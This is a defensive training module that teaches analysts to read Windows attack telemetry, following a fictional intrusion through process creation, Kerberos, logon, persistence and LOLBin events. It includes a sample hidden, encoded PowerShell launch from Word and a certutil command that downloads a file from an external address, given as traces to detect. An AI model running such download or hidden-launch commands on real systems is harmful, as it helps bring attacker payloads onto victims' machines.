# Module 32: Windows Attack Telemetry Deep Dive

Windows records a great deal about what happens on a machine. Most of it is routine, and a small part is the trace of an attack. This module teaches defenders to read that telemetry: which process started which, which events point to stolen credentials, how lateral movement and persistence appear in logs, and how to tell an administrator using built-in tools from an attacker doing the same. The focus is detection and response on systems you are responsible for.

The lessons follow one made-up intrusion at Lakeside Accounting, a small firm with a domain controller named DC01, a file server named FS01 and a workstation named WS-014 used by an employee called jsmith. The names and events are examples. Each lesson looks at the traces one stage of the attack leaves, so by the end you will have read the whole story from the logs.

## Lesson 1: Process lineage and command-line analysis

When jsmith opens an invoice that arrived by email, something on WS-014 may start doing things jsmith never asked for. The first place a defender looks is the list of programs that ran. By the end of this lesson you should be able to read a process creation event, follow the chain of parent and child programs, judge whether a command line is normal, and know which logging has to be switched on before any of this is possible.

### Every program has a parent

On Windows, every program is started by another program. When you double-click a document, Explorer starts Word. When a script runs, a shell starts it. The program that does the starting is the **parent process**, and the one that is started is the **child process**. Follow the parents upward and you reach the start of the sign-in session, and follow the children downward and you see everything a program caused. This chain is called **process lineage**.

Lineage is useful because normal software behaves predictably. Word starts a printing helper or opens a viewer, and it does not start a command shell that downloads files. A web server process starts worker processes, not `cmd.exe` running `whoami`. When the chain does not match what the software normally does, something has taken control of it, and the break in the chain shows you where.

### Where the record comes from

Windows does not record process starts unless you ask it to. Two sources matter. The first is the Security log event **4688**, "A new process has been created", which exists only if the audit policy "Audit Process Creation" is enabled. It records the new process's path, the account, and the parent. The second is **Sysmon**, a free Microsoft Sysinternals service that you install to get far more detail. Its event 1 records the process, the parent, the user, the file hashes, and the full command line.

The command line is the most important part. It is the exact text used to start the program, including all its options. Event 4688 does not record it unless you also turn on a separate setting, which is why an investigation without it can show that PowerShell ran but not what it was told to do. At Lakeside, both are on, so the log for WS-014 shows a Word process starting `powershell.exe` seconds after the invoice was opened.

### Reading a command line

A command line shows intent. Several patterns deserve attention. An **encoded command**, written as `-EncodedCommand` or `-enc`, hides the real instructions as a block of Base64 text. Legitimate scripts sometimes use it, but attackers like it because it hides the text from a casual reader and from simple searches. A hidden window option, such as `-WindowStyle Hidden`, suggests the user was not meant to see anything. A download from an internet address, or an unusually long string, suggests a payload is being fetched or hidden.

Here is a shortened example of what such an event shows:

```text
New Process Name:       C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
Creator Process Name:   C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE
Process Command Line:   powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0A...
```

Each line answers a question. The new process is PowerShell. Its parent is Word, which is unusual. The command line is hidden and encoded. Any one of these might have an innocent explanation, but all three together on the same event justify an investigation.

### Names can lie

An attacker can try to hide in the lineage. A program can be copied and renamed so that `svchost.exe` is not really the Windows service host. A process can be started with a falsified parent, called **parent spoofing**, so that its recorded parent looks harmless. So a name is only the start of the check. Also look at the full file path, since the real `svchost.exe` lives in `C:\Windows\System32`, at the file hash, which you can compare with known-good values, and at the digital signature. Sysmon's hash and image path fields are there for this purpose.

### Judging against what is normal

Lineage is judged against your own environment. A software installer may legitimately run command lines that look suspicious elsewhere. For this reason, good detections combine a few signals, such as an Office program as the parent of a script engine, and avoid alerting on every PowerShell start, which is far too common to be a useful signal.

Because command lines can include passwords typed as arguments, the logs themselves are sensitive. Restrict who can read them and where they are copied.

### In practice

To record command lines in the Security log, turn on the Group Policy setting Computer Configuration > Administrative Templates > System > Audit Process Creation > "Include command line in process creation events", and enable "Audit Process Creation" under Advanced Audit Policy Configuration > Detailed Tracking. Then list the latest process starts, with parent and command line, in a readable form:

```powershell
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4688} -MaxEvents 50 | ForEach-Object {
  $d = @{}
  ([xml]$_.ToXml()).Event.EventData.Data | ForEach-Object { $d[$_.Name] = $_.'#text' }
  [pscustomobject]@{ Time = $_.TimeCreated; Parent = $d.ParentProcessName; Process = $d.NewProcessName; CommandLine = $d.CommandLine }
}
```

`Get-WinEvent` reads the log, and the filter picks event 4688 only. Each event is converted to XML so the fields can be read by name instead of searching the message text. When one event looks odd, walk up: who is the parent, and what started that? Then walk down: what did this process start next?

### Common mistakes

- Treating a process name as proof it is the real program.
- Looking at a single event instead of the chain around it.
- Forgetting that command lines can contain passwords, so the logs themselves need protecting.
- Alerting on every PowerShell start rather than on the unusual parent or arguments.

### Key ideas

- Every process has a parent, and the chain of parents and children is its lineage.
- Event 4688 and Sysmon event 1 record process starts, but 4688 shows the command line only if you also enable it.
- Unusual parents and children, encoded commands, hidden windows and downloads are the signals to look for.
- Names, parents and paths can be faked, so check the path, hash and signature too.
- Judge lineage against what is normal in your environment.

### Key terms

- **Process lineage**: the chain of parent and child processes.
- **Parent process**: the program that started another program.
- **Event 4688**: the Windows Security event for a new process.
- **Sysmon**: a Microsoft Sysinternals service that records detailed system activity.
- **Command line**: the full text used to start a program, including its arguments.
- **Encoded command**: PowerShell instructions hidden as Base64 text.

## Lesson 2: Credential access signals: LSASS access and Kerberos events

On WS-014, the hidden PowerShell has given the attacker a foothold with only jsmith's rights, which is not enough to reach the file server. The next goal is a better key. Attackers go looking for credentials they can reuse, and in doing so they touch particular parts of Windows. After this lesson you should know where credentials live, which events show someone reaching for them, and how to recognise two common ticket and password attacks in Kerberos logs.

### Where Windows keeps secrets in memory

When someone signs in to Windows, the system needs to remember proof of who they are, so that they do not have to type their password for every file share they open. The program that handles this is the **Local Security Authority Subsystem Service**, whose process is `lsass.exe` and is called **LSASS**. It keeps sign-in secrets, such as password hashes and Kerberos tickets, in its memory while the user is signed in.

That makes LSASS the best-known target on a Windows machine. Credential theft tools read LSASS's memory, either directly or by making a copy of it, called a memory dump, and carry the contents away to read at leisure. An administrator who signs in to a compromised machine leaves their secrets there, which is why one compromised workstation can lead to many others.

### Watching for access to LSASS

The event that shows this is Sysmon event 10, "process accessed". It records which process opened another and with what **access rights**, a set of permissions shown as a hexadecimal number called the access mask. Normal software seldom needs to read LSASS memory, and tools that do tend to ask for particular rights, so the combination of an unexpected caller and a broad access mask is a strong signal. Some legitimate programs do the same, such as security software and backup agents. So the practical approach is to list the callers you see in your environment, approve the genuine ones, and alert on any new one.

Prevention works alongside detection. Windows can run LSASS as a **protected process light**, set by the registry value `RunAsPPL` under `HKLM\SYSTEM\CurrentControlSet\Control\Lsa`, which stops ordinary programs from opening it. **Credential Guard** goes further on supported systems by moving the secrets into a part of memory isolated by virtualisation, so even code running as administrator cannot read them. And you reduce the harvest by keeping administrators from signing in to machines you do not trust, so fewer secrets sit in memory to begin with.

### How Kerberos leaves traces

In an Active Directory domain, most sign-ins use **Kerberos**, a protocol based on tickets. The idea is that you prove who you are once and receive a ticket, instead of sending your password around. There are two steps. First the user asks the domain controller for a **ticket-granting ticket**, which is event **4768**. Then, to use a particular service such as a file share, the user presents that ticket and asks for a **service ticket** for it, event **4769**. When the first step fails because the proof was wrong, the domain controller logs **4771**, "Kerberos pre-authentication failed". These events are written on the domain controller, so a defender looks there.

### Two attacks, and how they look

The first attack is **Kerberoasting**. Any domain user can ask for a service ticket for any service account, and part of that ticket is encrypted with a key derived from the service account's password. An attacker requests many tickets, takes them away and guesses the password offline, with no failed logons to alert anyone. The traces are in event 4769: one user requesting tickets for many different service accounts in a short time, and tickets using the older **RC4** encryption, shown as the ticket encryption type `0x17`, in a domain where the newer AES types (`0x11` and `0x12`) are normal.

The second attack is **password guessing**, where an attacker tries many passwords against one or many accounts. If they try one common password across many accounts, to avoid locking any of them out, it is called a spray. The traces are many failed logons from one source: event 4625 for failed sign-ins in general, and event 4771 for failed Kerberos pre-authentication, across many different account names.

A single failed logon means nothing, because people mistype. The signal is volume and spread: many accounts, one source, a short time. When you find it, check whether any of the guesses succeeded: a run of failures followed by one success for the same account from the same source is the pattern that turns a nuisance into an incident, and the account involved should have its password reset at once.

### In practice

On a domain controller you administer, look for service tickets requested with RC4:

```powershell
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4769} -MaxEvents 500 | ForEach-Object {
  $d = @{}
  ([xml]$_.ToXml()).Event.EventData.Data | ForEach-Object { $d[$_.Name] = $_.'#text' }
  if ($d.TicketEncryptionType -eq '0x17') { [pscustomobject]@{ Time=$_.TimeCreated; Account=$d.TargetUserName; Service=$d.ServiceName; From=$d.IpAddress } }
} | Select-Object -First 20
```

This reads the last 500 service ticket events and prints those that used RC4, with who asked for what and from where. If the list is large, find which accounts are involved. Old service accounts with weak passwords are the targets, so move them to AES encryption or, better, to **group managed service accounts (gMSAs)**, where Windows creates and rotates a long random password automatically. Remember that a domain has several domain controllers and a request can land on any of them, so collect and search all their logs, ideally centrally.

### Common mistakes

- Alerting on every LSASS access instead of tuning for unexpected callers and rights.
- Ignoring service accounts with old, weak passwords.
- Reading only one domain controller's log when requests are spread across several.
- Treating a single failed logon as an attack.

### Key ideas

- LSASS holds sign-in secrets in memory, so it is the main target for credential theft.
- Sysmon event 10 shows who opened LSASS and with which rights. Approve known callers and alert on new ones.
- RunAsPPL, Credential Guard and limiting where administrators sign in reduce what can be stolen.
- Domain controllers log 4768 (ticket-granting ticket), 4769 (service ticket) and 4771 (failed pre-authentication).
- Kerberoasting looks like one account requesting many service tickets, often with RC4. Password spraying looks like many failures from one source.

### Key terms

- **LSASS**: the Local Security Authority Subsystem Service, which handles sign-in and holds secrets in memory.
- **Kerberos**: the ticket-based authentication protocol used in Active Directory.
- **Kerberoasting**: requesting service tickets to guess the service account's password offline.
- **Credential Guard**: a Windows feature that isolates secrets using virtualisation.
- **gMSA**: a group managed service account whose password Windows manages automatically.
- **Password spraying**: trying one or a few common passwords against many accounts.

## Lesson 3: Lateral movement telemetry: logon types, service installs and WMI

The attacker now has an administrator's credentials from WS-014 and wants the file server, FS01, where Lakeside keeps its clients' records. Moving from one machine to another is called **lateral movement**, and it is the stage where one compromised laptop becomes a company-wide incident. The good news for a defender is that every move leaves a record on the destination, and often on the source. This lesson shows how to read those records.

### How a sign-in is recorded

Whenever an account signs in to a Windows machine, that machine writes event **4624**, "An account was successfully logged on". The event says who signed in, from which address and workstation name, and also how, in a field called the **logon type**, a number that describes the kind of sign-in. These are the ones to know.

| Logon type | Meaning | Example |
| --- | --- | --- |
| 2 | Interactive | Someone typing at the keyboard |
| 3 | Network | Opening a file share, running a remote command |
| 4 | Batch | A scheduled task running |
| 5 | Service | A service starting under an account |
| 7 | Unlock | Unlocking a locked screen |
| 10 | Remote interactive | A Remote Desktop session |
| 11 | Cached interactive | Signing in with stored credentials when the domain is unreachable |

Logon types 3 and 10 are the ones that matter for lateral movement, because they are how one machine reaches another. A type 3 logon on FS01 from WS-014's address, using an administrator account, is the footprint of someone connecting across the network.

### Reading the source as well as the destination

An investigation needs three details from the event: the account, the source address and the workstation name. A defender asks whether this account usually signs in from that machine. An administrator account signing in from jsmith's workstation, which that administrator never uses, is out of place. A service account suddenly doing an interactive logon, type 2 or 10, is also out of place, because service accounts run software and nobody should be sitting at a screen as them.

Event 4624 is written on the destination, so you will only find it if you look at the right machine. That is why centralising logs matters: with all the machines' events in one place, you can see the same account appearing on WS-014, then FS01, then another server within minutes.

### Remote execution and service installs

Signing in is only the first step. The attacker then needs to run commands on the new machine. Several built-in paths exist: Remote Desktop, **remote PowerShell** through **WinRM** (Windows Remote Management), remote control of Windows services, and **WMI** (Windows Management Instrumentation), a management interface that can also start programs on other computers. All of them produce a network logon on the target, followed by process creation events from lesson 1.

A common technique is to install a short-lived service. Installing a service lets a program run with high privileges, and remote administration tools do this routinely. It is recorded as event **7045** in the System log and event **4697** in the Security log. A service that appears, runs once and disappears within seconds, with a random name and a command that launches PowerShell or `cmd.exe`, is a strong sign of remote execution. A legitimate service install, by contrast, usually happens during a software deployment that someone expected.

WMI deserves a word of its own, because it is a normal part of how administrators manage many machines. When it is used remotely, the command runs inside a Windows helper process on the target, called `WmiPrvSE.exe`, so the lineage from lesson 1 shows that helper as the parent of the unexpected program. That is a useful clue: a command shell or PowerShell whose parent is `WmiPrvSE.exe` was very probably started remotely, and the network logon recorded a moment earlier tells you from where. In the same way, a PowerShell session started by WinRM has the `wsmprovhost.exe` process as its parent.

### Using the baseline

Lateral movement is easier to detect once you know what normal looks like. In most organisations, workstations rarely connect to other workstations, because people use servers for shared resources. So a workstation-to-workstation network logon is unusual. The type 3 logons that occur normally, such as a user opening a share on a file server, are far more common, which is why type 3 on its own is not a signal. The pattern is: an account that is rarely seen on this machine, from a source that rarely talks to it, followed by a service install or an unusual process. Put the pieces on a timeline. At Lakeside the timeline reads: 14:02 a hidden PowerShell starts on WS-014; 14:19 an administrator account makes a type 3 logon on FS01 from WS-014's address; 14:19 a new service appears on FS01 and runs a command shell. Each event alone could be explained, but in sequence, within seconds, they are one story. Building timelines like this, from the destination and the source together, is the core skill of this lesson.

### In practice

List the network and remote interactive logons for one account over the last day, with where they came from:

```powershell
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4624; StartTime=(Get-Date).AddHours(-24)} | ForEach-Object {
  $d = @{}
  ([xml]$_.ToXml()).Event.EventData.Data | ForEach-Object { $d[$_.Name] = $_.'#text' }
  if ($d.TargetUserName -eq 'jsmith' -and $d.LogonType -in '3','10') {
    [pscustomobject]@{ Time=$_.TimeCreated; Type=$d.LogonType; From=$d.IpAddress; Workstation=$d.WorkstationName }
  }
} | Select-Object -First 20
```

Replace `jsmith` with the account you are reviewing. Then look for new services around the same times in the System log, using event 7045. If an account signed in to several machines within a few minutes, ask whether that fits the person's job. A help desk technician might, an accounts clerk would not.

### Common mistakes

- Treating all type 3 logons as suspicious: file shares generate many.
- Ignoring service accounts that suddenly sign in interactively.
- Not centralising logs, so movement across machines cannot be followed.
- Looking only at the destination and missing the source.

### Key ideas

- Event 4624 records each successful sign-in on the machine that was signed in to, with a logon type.
- Types 3 and 10 connect machines to each other. Judge them by account, source and time against what is normal.
- Remote tools leave network logons, process creations and often a new service (7045 or 4697).
- Workstation-to-workstation connections are rare, so they stand out once you know the baseline.
- Collect logs from all machines in one place so a path through the network can be followed.

### Key terms

- **Logon type**: a number in event 4624 that says how the user signed in.
- **Lateral movement**: moving from one compromised system to others.
- **Event 7045**: a record that a new service was installed.
- **WinRM**: Windows Remote Management, the service behind remote PowerShell.
- **WMI**: Windows Management Instrumentation, a management interface that can also run remote commands.

## Lesson 4: Persistence telemetry: scheduled tasks, Run keys and WMI subscriptions

By now the attacker has reached FS01, but also knows that machines restart and users sign out, and that all this progress could vanish the next time WS-014 reboots. So they make sure their access returns by itself. A way to run again after a restart or sign-in is called **persistence**. After this lesson you should be able to name the common persistence places, say which events and commands reveal them, and remove one safely once it has been recorded as evidence.

### Why attackers need a way back

Persistence matters because it turns a one-time break-in into an ongoing one. If the attacker's program runs only in memory, a reboot ends it. If they add an entry that Windows runs at start-up, it comes back every time. For the defender the same fact is useful: persistence mechanisms are stored on the machine, so there is something to find even after the attacker's session has ended. A short list of places covers most cases, and each one has a record.

### Scheduled tasks

A **scheduled task** tells Windows to run a program at a time or event, such as every day at 3 a.m. or when any user signs in. Attackers like it because it can run with high privileges and does not need a file in an obvious startup location. Security event **4698** records a task creation, if the audit policy for it is on, and the **Task Scheduler operational log**, `Microsoft-Windows-TaskScheduler/Operational`, records task registration and each run once the log is enabled. When reviewing a task, check three things: the action, which is the program and arguments it runs, the account it runs as, and the trigger that starts it. A task named like a Windows component but running a script from a user's temporary folder is a classic find.

### Run keys and services

The registry holds several places where programs start at sign-in. The best known are the **Run keys**, `HKLM\Software\Microsoft\Windows\CurrentVersion\Run`, which applies to everyone using the machine, and the same path under `HKCU`, which applies to one user and needs no administrator rights to change. A value there names a program to start at sign-in. The matching `RunOnce` keys run an entry one time. The registry changes can be recorded by Sysmon events 12, 13 and 14: event 12 covers keys and values being created or deleted, event 13 a value being set, and event 14 a key or value being renamed.

A **service** is a program that Windows starts at boot, often as the powerful SYSTEM account. New or changed services are recorded in events 7045 and 4697, as lesson 3 showed. An attacker who installed a service to move laterally may simply leave it in place.

### WMI event subscriptions

The least visible method uses WMI. A **WMI event subscription** is a stored rule that says "when this happens, run that". It has three parts: a **filter**, which defines the event to wait for such as a particular time or a user sign-in, a **consumer**, which defines what to run, and a **binding**, which ties the two together. Once created, it lives in the WMI repository, not in any startup folder or Run key, so a defender who only checks the usual places will miss it. Sysmon records it: event 19 for a filter, 20 for a consumer and 21 for a binding.

### Accounts and other places

Persistence does not have to be a program. A new local or domain account created for the attacker, recorded as event **4720**, or an existing account added to a privileged group, recorded as **4732** when the group is local, gives them a way back with a normal password. The **Startup folder**, which holds shortcuts that run at sign-in, is another simple place. There is one per user and one shared by all users, under the Start Menu's Programs folder, so a defender lists both. Group membership matters most when the group is powerful: a new member of the local Administrators group on a server, or of Domain Admins in the domain, deserves an immediate question to whoever manages access. Compare each change with your records of approved requests; if nobody can say who asked for it, treat it as hostile until shown otherwise.

### Comparing with a baseline

With so many places, you cannot judge each entry on sight. The method is to keep a **baseline**, a known-good list of the programs set to start automatically on a machine, taken when it was clean. Later changes then stand out. Microsoft's free Autoruns tool from Sysinternals lists these places in one view, which makes building a baseline quick. Take the baseline when a machine is freshly built, or after you have verified it, save it somewhere the machine itself cannot change, and repeat it on a schedule. The comparison is then a short list of differences, and most of them will be software updates you can explain. The few that you cannot explain are where the investigation starts. For many machines at once, the same idea works with an endpoint tool that reports autostart changes to a central place.

### In practice

List the tasks that are not disabled, with the program each runs:

```powershell
Get-ScheduledTask | Where-Object State -ne 'Disabled' |
  Select-Object TaskName, TaskPath, @{n='Run';e={$_.Actions.Execute}}
```

Then read the two Run keys:

```powershell
Get-ItemProperty 'HKLM:\Software\Microsoft\Windows\CurrentVersion\Run'
Get-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
```

For WMI subscriptions, list the three parts in turn and read them together:

```powershell
Get-CimInstance -Namespace root\subscription -ClassName __EventFilter
Get-CimInstance -Namespace root\subscription -ClassName __EventConsumer
Get-CimInstance -Namespace root\subscription -ClassName __FilterToConsumerBinding
```

Only remove an item after you have recorded it as evidence, with a screenshot or an export and the time you found it, and confirmed it is not business software. Then work out how it got there: removing the entry while leaving the program that created it means it comes back.

### Common mistakes

- Checking only the Run key and missing tasks, services and WMI.
- Deleting a persistence item before saving evidence and finding where it came from.
- Removing the item but not the program that created it.
- Not reviewing newly created local administrator accounts.

### Key ideas

- Persistence is a way to run again after a restart or sign-in, and it is stored on the machine.
- The common places are scheduled tasks (4698), Run keys (Sysmon 12 to 14), services (7045, 4697) and WMI subscriptions (Sysmon 19 to 21).
- New accounts (4720) and privileged group changes (4732) are persistence too.
- For each item check the action, the account and the trigger.
- Compare against a baseline, record evidence before removing anything, and remove the cause as well as the entry.

### Key terms

- **Persistence**: a method to keep access across restarts and sign-outs.
- **Scheduled task**: a Windows entry that runs a program at a set time or event.
- **Run key**: a registry location whose entries start at sign-in.
- **WMI subscription**: a stored rule, made of a filter, a consumer and a binding, that runs a response when a WMI event occurs.
- **Baseline**: a record of what normal looks like.

## Lesson 5: Living-off-the-land binaries: admin use or abuse

Back at WS-014, an analyst notices that `certutil.exe` was run with an address on the internet. It is a genuine Microsoft program that comes with Windows, so no antivirus flags it. Is it an administrator at work, or the attacker? This lesson teaches you to answer that question. You will learn what these tools are, why attackers choose them, and a repeatable way to decide whether one use is routine or hostile.

### Why attackers use what is already there

Bringing your own tools to a target has a cost: the files can be scanned, blocked and flagged as malware. Windows already includes programs that can download files, run code and talk to other machines. Attackers who use them are said to be **living off the land**, and the programs are called **living-off-the-land binaries**, or **LOLBins**. Common ones include PowerShell, `certutil`, `bitsadmin`, `mshta`, `rundll32` and `wmic`. Note that `wmic` is deprecated and has been removed from Windows 11 version 24H2 and later, so you will meet it mostly on older systems.

Each was built for an honest purpose. `certutil` manages certificates, and `bitsadmin` manages background file transfers. But `certutil` can also download a file from a web address, and `bitsadmin` can fetch a payload and run it afterwards. Since these programs are signed by Microsoft and used by administrators every day, simple allow-and-block lists do not help much. Whether a use is routine or abusive depends on how the tool is used, not on which tool it is.

### Context is the evidence

Because the tool tells you little, you read the context around it. Five things matter: the parent process, the user, the time, the arguments and the destination. Compare two events. In one, an administrator on a server runs `certutil -store my` to list a certificate store during a renewal. In the other, a finance employee's laptop runs `certutil -urlcache -split -f http://203.0.113.20/a.txt` straight after Outlook opened an attachment. The first is the tool doing its job. The second reaches an external address, writes a file and follows an email attachment, and no finance employee has a reason to do it.

### Knowing what your administrators do

The strongest defence is knowing your own normal. Make a baseline of which tools your administrators use, from which machines and accounts, and when. Then an administrator running `certutil` from the admin workstation during working hours is expected, and the same command from a receptionist's computer is not. Alerts built on the difference between the two are more accurate than alerts on the tool alone. If the administrators change, or a new contractor starts using a tool, update the baseline, otherwise the alerts become noise and people stop reading them. It also helps to talk to the administrators directly. Ask which tools they actually use and why. Often a single conversation removes a whole class of false alarms, and sometimes it reveals a habit, such as running scripts from a personal download folder, that is worth changing.

### Reducing what is available

You can also make the tools harder to abuse. **AppLocker** and Windows Defender Application Control, now named **App Control for Business**, let you decide which programs may run, so you can stop ordinary users from running tools that only administrators need. PowerShell offers **Constrained Language Mode**, which limits the risky features of the language. And logging adds visibility: **script block logging** records the content of the script blocks PowerShell processes, as event **4104** in the PowerShell Operational log. **Module logging** records pipeline details, and process creation with command lines (lesson 1) covers the rest. These must be turned on before an incident, since they cannot record the past.

### A reference for building detections

The community project **LOLBAS** (Living Off The Land Binaries, Scripts and Libraries) keeps a list of legitimate Windows programs, what each can be abused for and what the abuse looks like. It is a useful starting point when you build a detection or check a suspicious command, in the same spirit as the MITRE ATT&CK framework that describes the behaviours. Treat the list as a map of what to watch, not as a complete rule set. New abuses are found regularly, and a defender who only matches listed commands will miss variants, so use it to understand the idea behind each case, which is what lets you spot a variant it has not listed. Also remember that the list describes capabilities, not intent. Every entry is a real, useful administration tool, and your job is to separate the two uses with the context described above.

### A triage routine

When a LOLBin event is flagged, work through the same questions each time, so you do not skip one:

1. Who ran it, and is that person expected to use this tool?
2. What started it (the parent process)?
3. What do the arguments do? Does the command reach the internet or a new host?
4. Did it write a file, and where?
5. What happened next on the same machine in the following minutes?
6. If it is still unclear, ask the administrator, and isolate the host if the answer does not fit.

At Lakeside, the answers are: jsmith, who does not use `certutil`; started by PowerShell, which Word started; the arguments download a file from an external address; a file was written to a temporary folder; and a scheduled task appeared minutes later. That is not administration, and the host is isolated from the network while the analysts investigate. Notice that the routine does not need the file to be recognised as malware: the decision comes from who, what, where and what followed. Write the answers into the incident ticket as you go, since the next analyst, or you in a month, will need to see why the alert was judged hostile and not simply closed.

### In practice

Read the most recent PowerShell script block logs:

```powershell
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-PowerShell/Operational'; Id=4104} -MaxEvents 20 |
  Select-Object TimeCreated, Message
```

Script block logging is enabled by Group Policy under Administrative Templates > Windows Components > Windows PowerShell > "Turn on PowerShell Script Block Logging". If this query returns nothing on a machine you manage, logging is probably off, and that is the first thing to fix.

### Common mistakes

- Blocking or alerting on a tool without understanding who legitimately needs it.
- Trusting a binary because it is signed by Microsoft.
- Forgetting to turn on script block logging before an incident.
- Closing an alert after asking the user, without confirming with someone else.

### Key ideas

- LOLBins are legitimate Windows tools that attackers use because they are already present and trusted.
- The same tool can be administration or abuse, so judge by parent, user, time, arguments and destination.
- A baseline of what your administrators really do makes abuse stand out.
- AppLocker, App Control, Constrained Language Mode and script block logging (4104) reduce risk and add visibility, but only if enabled in advance.
- Use a fixed triage routine, and confirm doubtful cases with someone other than the person involved.

### Key terms

- **LOLBin**: a legitimate system binary that can be misused.
- **Script block logging**: PowerShell logging that records the code that runs.
- **AppLocker / App Control**: Windows features that control which programs may run.
- **Constrained Language Mode**: a PowerShell mode that limits risky language features.
- **LOLBAS**: a community list of Windows programs that can be misused, and how.
